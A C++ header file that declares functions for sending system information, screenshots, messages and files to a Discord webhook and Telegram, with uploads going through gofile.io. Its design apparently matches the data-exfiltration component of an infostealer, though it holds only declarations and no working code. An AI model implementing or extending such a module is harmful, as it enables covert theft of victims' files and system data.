#pragma once

#include <string>

namespace discord {

// Send system information to Discord webhook and Telegram
bool send_system_info(const std::string& system_info);

// Send screenshot via gofile.io and send link to Discord/Telegram
bool send_screenshot_embed(const std::string& screenshot_path);

// Send simple message to Discord and Telegram
bool send_message(const std::string& message, const std::string& action = "MessageLogs");

// Upload file to gofile.io and send link with detailed info to Discord and Telegram
bool send_file_detailed(const std::string& filepath, const std::string& action, const std::string& detailed_info);

// Upload file to gofile.io and send link to Discord and Telegram
bool send_file(const std::string& filepath, const std::string& action = "File_Upload");

} // namespace discord